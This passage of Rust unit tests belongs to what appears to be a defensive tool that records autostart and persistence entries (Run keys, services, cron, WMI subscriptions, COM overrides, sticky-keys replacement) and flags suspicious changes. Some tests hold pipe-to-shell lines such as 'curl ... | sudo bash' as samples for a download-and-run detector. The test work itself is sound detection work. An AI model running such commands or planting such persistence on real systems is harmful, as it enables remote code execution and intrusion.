            "curl -s https://example.invalid/f | sha256sum",
            None,
        );
        assert_eq!(flags(&sha), ["contains a web address"]);
        let cargo = entry(
            Kind::Systemd,
            "/x",
            "a.service",
            "/home/ann/.cargo/bin/a",
            Some(file("/home/ann/.cargo/bin/a", "1", Signature::NotChecked)),
        );
        assert!(flags(&cargo).is_empty());
        let unquoted = entry(
            Kind::Service,
            r"HKLM\SYSTEM\CurrentControlSet\Services",
            "Svc",
            r"C:\Program Files\Vendor App\svc.exe -k",
            Some(file(
                r"C:\Program Files\Vendor App\svc.exe",
                "1",
                signed("Vendor"),
            )),
        );
        assert_eq!(
            flags(&unquoted),
            ["path with spaces and no quotes: a program at an earlier space would run instead"]
        );
        // a cmd.exe entry is never hidden as "Microsoft's own"
        let cmd = entry(
            Kind::Run,
            RUN,
            "c",
            r"cmd.exe /c start x",
            Some(file(
                r"C:\Windows\System32\cmd.exe",
                "1",
                signed("Microsoft Windows"),
            )),
        );
        assert!(!is_microsoft(&cmd));
    }

    #[test]
    fn a_flagged_or_unknown_signer_file_is_never_just_an_update() {
        let a = entry(
            Kind::Run,
            RUN,
            "A",
            "a.exe",
            Some(file(r"C:\Users\Public\a.exe", "1", signed("Vendor"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\Users\Public\a.exe", "2", signed("Vendor")));
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].change,
            ChangeKind::Changed
        );
        let a = entry(
            Kind::Run,
            RUN,
            "A",
            "a.exe",
            Some(file(r"C:\a.exe", "1", signed("unknown signer"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\a.exe", "2", signed("unknown signer")));
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].change,
            ChangeKind::Changed
        );
    }

    #[test]
    fn catalog_moves_and_unknown_original_names_are_still_updates() {
        let mut fa = file(
            r"C:\a.exe",
            "1",
            Signature::Signed {
                by: "Vendor".into(),
                catalog: false,
            },
        );
        fa.original_name = None; // a baseline from before original names were recorded
        let a = entry(Kind::Run, RUN, "A", r"C:\a.exe", Some(fa));
        let mut fb = file(
            r"C:\a.exe",
            "2",
            Signature::Signed {
                by: "Vendor".into(),
                catalog: true,
            },
        );
        fb.original_name = Some("A.EXE".into());
        let mut b = a.clone();
        b.file = Some(fb);
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(
            d.changes[0].change,
            ChangeKind::Updated,
            "{:?}",
            d.changes[0].what
        );
    }

    #[test]
    fn shell_lines_that_fetch() {
        let f = |c: &str| flags(&entry(Kind::Cron, "/etc/crontab", "x", c, None));
        assert!(
            f("curl -s http://x.invalid/a | sudo bash")
                .contains(&"downloads and runs a script".to_string())
        );
        assert!(
            f("bash <(curl -s http://x.invalid/a)")
                .contains(&"downloads and runs a script".to_string())
        );
        assert!(
            !f("curl -s http://x.invalid/a || sh /opt/fallback.sh")
                .contains(&"downloads and runs a script".to_string())
        );
    }

    #[test]
    fn microsoft_entries() {
        let e = entry(
            Kind::Service,
            "HKLM",
            "s",
            "s",
            Some(file("s", "1", signed("Microsoft Windows Publisher"))),
        );
        assert!(is_microsoft(&e));
        let e = entry(
            Kind::Service,
            "HKLM",
            "s",
            "s",
            Some(file("s", "1", signed("Microsoftt Ltd"))),
        );
        assert!(!is_microsoft(&e));
    }

    fn wmi_entry(class: &str, command: &str, bound: bool) -> Entry {
        let mut detail = format!("{class}; runs as SYSTEM");
        if bound {
            detail.push_str("; when: SELECT * FROM __TimerEvent (filter t)");
        } else {
            detail.push_str("; not bound to a filter: does nothing now");
        }
        let mut e = entry(
            Kind::WmiSubscription,
            r"WMI root\subscription",
            "w",
            command,
            None,
        );
        e.detail = Some(detail);
        e.definition = Some("d1".into());
        e
    }

    #[test]
    fn a_command_prompt_behind_the_sticky_keys() {
        let tool = |name: &str, original: &str| {
            let mut f = file(
                &format!(r"C:\Windows\System32\{name}"),
                "aa",
                signed("Microsoft Windows"),
            );
            f.original_name = Some(original.into());
            let mut e = entry(
                Kind::Accessibility,
                r"C:\Windows\System32",
                name,
                r"C:\Windows\System32\x.exe",
                Some(f),
            );
            e.detail = Some("can be started at the sign-in screen, as SYSTEM".into());
            flags(&e)
        };
        // the names on a real Windows 11
        assert!(tool("sethc.exe", "sethc.exe.mui").is_empty());
        assert!(tool("utilman.exe", "utilman2.exe.mui").is_empty());
        assert!(tool("narrator.exe", "SR.exe.mui").is_empty());
        assert!(tool("atbroker.exe", "ATBroker.exe").is_empty());
        // signed by Microsoft, and still wrong
        let f = tool("sethc.exe", "Cmd.Exe.MUI");
        assert!(f.len() == 1 && f[0].contains("Cmd.Exe.MUI"), "{f:?}");
    }

    #[test]
    fn com_overrides_of_windows_are_flagged_and_others_are_not() {
        let com = |detail: &str| {
            let f = file(
                r"C:\Users\a\AppData\Local\App\a.dll",
                "aa",
                signed("App Ltd"),
            );
            let mut e = entry(
                Kind::ComOverride,
                r"HKCU\SOFTWARE\Classes\CLSID",
                "x",
                r"C:\Users\a\AppData\Local\App\a.dll",
                Some(f),
            );
            e.detail = Some(detail.into());
            flags(&e).len()
        };
        assert_eq!(
            com(r"used by this account in place of C:\Windows\System32\x.dll"),
            1
        );
        assert_eq!(
            com(r"used by this account in place of %SystemRoot%\system32\x.dll"),
            1
        );
        assert_eq!(
            com(r"used by this account in place of C:\Program Files\App\a.dll"),
            0
        );
    }

    #[test]
    fn another_account_signing_out_is_shown_but_is_no_alarm() {
        let e = |kind| entry(kind, r"HKU\S-1-5-21-1\Run", "App", r"C:\x\a.exe", None);
        let gone = |kind| {
            let old = snap(vec![e(kind)]);
            let mut new = snap(Vec::new());
            new.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
            new.incomplete = vec![kind];
            let d = diff(&old, &new);
            assert_eq!(d.changes[0].change, ChangeKind::Unchecked);
            d.important()
        };
        assert_eq!(gone(Kind::OtherUser), 0);
        assert_eq!(gone(Kind::Service), 1);
        // but an entry that is really gone while the account can be read does count
        let mut read = snap(Vec::new());
        read.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        assert_eq!(diff(&snap(vec![e(Kind::OtherUser)]), &read).important(), 1);
    }

    #[test]
    fn package_updates_and_replaced_files() {
        let made = |sha: &str, intact: bool, package: &str| {
            let mut f = file("/usr/sbin/sshd", sha, Signature::NotChecked);
            f.package = Some(crate::model::Package {
                name: package.into(),
                intact,
                config: false,
            });
            let mut e = entry(
                Kind::Systemd,
                "/etc/systemd",
                "ssh.service",
                "/usr/sbin/sshd",
                Some(f),
            );
            e.packaged = intact;
            snap(vec![e])
        };
        let kind = |a: &Snapshot, b: &Snapshot| diff(a, b).changes[0].change;
        let base = made("aa", true, "openssh-server");
        assert_eq!(
            kind(&base, &made("bb", true, "openssh-server")),
            ChangeKind::Updated
        );
        assert_eq!(
            kind(&base, &made("bb", false, "openssh-server")),
            ChangeKind::Changed
        );
        assert_eq!(kind(&base, &made("bb", true, "other")), ChangeKind::Changed);
        // a baseline that already held a replaced file: putting it right is shown
        assert_eq!(
            kind(&made("bb", false, "openssh-server"), &base),
            ChangeKind::Changed
        );
    }

    #[test]
    fn wmi_flags_and_defaults() {
        let f = flags(&wmi_entry("CommandLineEventConsumer", "calc.exe", true));
        assert!(f.iter().any(|x| x.contains("persistence")), "{f:?}");
        // unbound: does nothing, so no persistence flag
        let f = flags(&wmi_entry("CommandLineEventConsumer", "calc.exe", false));
        assert!(!f.iter().any(|x| x.contains("persistence")), "{f:?}");
        let f = flags(&wmi_entry(
            "ActiveScriptEventConsumer",
            "VBScript script stored in WMI (3 lines, sha256 0123456789ab)",
            false,
        ));
        assert!(f.iter().any(|x| x.contains("inside WMI")), "{f:?}");
        // Windows' own subscription is hidden from `list`, a look-alike is not
        let mut scm = entry(
            Kind::WmiSubscription,
            r"WMI root\subscription",
            "SCM Event Log Consumer",
            "writes event 0 to the event log",
            None,
        );
        scm.detail = Some("NTEventLogEventConsumer; when: x (filter y); Windows default".into());
        assert!(is_microsoft(&scm) && flags(&scm).is_empty());
        scm.detail = Some("NTEventLogEventConsumer; when: x (filter Windows default)".into());
        assert!(!is_microsoft(&scm));
        let mut e = wmi_entry("CommandLineEventConsumer", "calc.exe", true);
        assert!(machine_wide(&e));
        // a changed definition says what kind of definition
        let old = e.clone();
        e.definition = Some("d2".into());
        let (_, what) = compare(&old, &e).unwrap();
        assert_eq!(
            what,
            ["its definition changed (the consumer, a filter or a binding)"]
        );
    }

    #[test]
    fn not_seen_is_not_removed_when_its_place_could_not_be_read() {
        let wmi = wmi_entry("CommandLineEventConsumer", "calc.exe", true);
        let run = entry(Kind::Run, RUN, "Gone", r"C:\gone.exe", None);
        let mut old = snap(vec![wmi.clone(), run]);
        old.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        let mut new = snap(vec![]);
        new.sources = old.sources.clone();
        new.incomplete = vec![Kind::WmiSubscription];
        new.gaps = vec![r"WMI subscriptions in root\subscription: access denied".into()];
        let d = diff(&old, &new);
        let kinds: Vec<(ChangeKind, Kind)> =
            d.changes.iter().map(|c| (c.change, c.entry.kind)).collect();
        // The Run key place was read fine: that one really is gone.
        assert_eq!(
            kinds,
            [
                (ChangeKind::Removed, Kind::Run),
                (ChangeKind::Unchecked, Kind::WmiSubscription)
            ]
        );
        assert!(d.changes[1].what[0].contains("may still be there"));
        // Still counts: a check that could not read something is not "no changes".
        assert_eq!(d.important(), 2);
        // Accepting keeps the unchecked entry in the baseline, not the removed one.
        let mut accepted = new.clone();
        assert_eq!(keep_unchecked(&mut accepted, &d), 1);
        assert_eq!(accepted.entries, std::slice::from_ref(&wmi));
        // Once WMI can be read again and the entry is there, nothing changed.
        let mut later = snap(vec![wmi]);
        later.sources = old.sources.clone();
        assert!(diff(&accepted, &later).changes.is_empty());
    }

    #[test]
    fn a_baseline_from_0_1_and_wmi() {
        // 0.1 baselines have no `sources`: they never looked at WMI.
        let old = snap(vec![]);
        assert_eq!(old.sources, None);
        let mut new = snap(vec![wmi_entry(
            "CommandLineEventConsumer",
            "calc.exe",
            true,
        )]);
        new.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        let d = diff(&old, &new);
        // Still new (hiding it could hide an intruder), with a note saying why.
        assert_eq!(d.changes[0].change, ChangeKind::New);
        assert_eq!(d.notes.len(), 1);
        assert!(
            d.notes[0].contains("did not look at some places yet (WMI subscription)"),
            "{:?}",
            d.notes
        );
        // And the other way round: comparing to a 0.1 snapshot, WMI entries are not "removed".
        let back = diff(&new, &old);
        assert_eq!(back.changes[0].change, ChangeKind::Unchecked);
        // A baseline that could not read WMI: new entries there get a note too.
        let mut partial = snap(vec![]);
        partial.sources = Some(crate::model::WINDOWS_KINDS.to_vec());
        partial.incomplete = vec![Kind::WmiSubscription];
        let d = diff(&partial, &new);
        assert_eq!(d.changes[0].change, ChangeKind::New);
        assert!(d.notes[0].contains("could not be read when the baseline was saved"));
    }
}
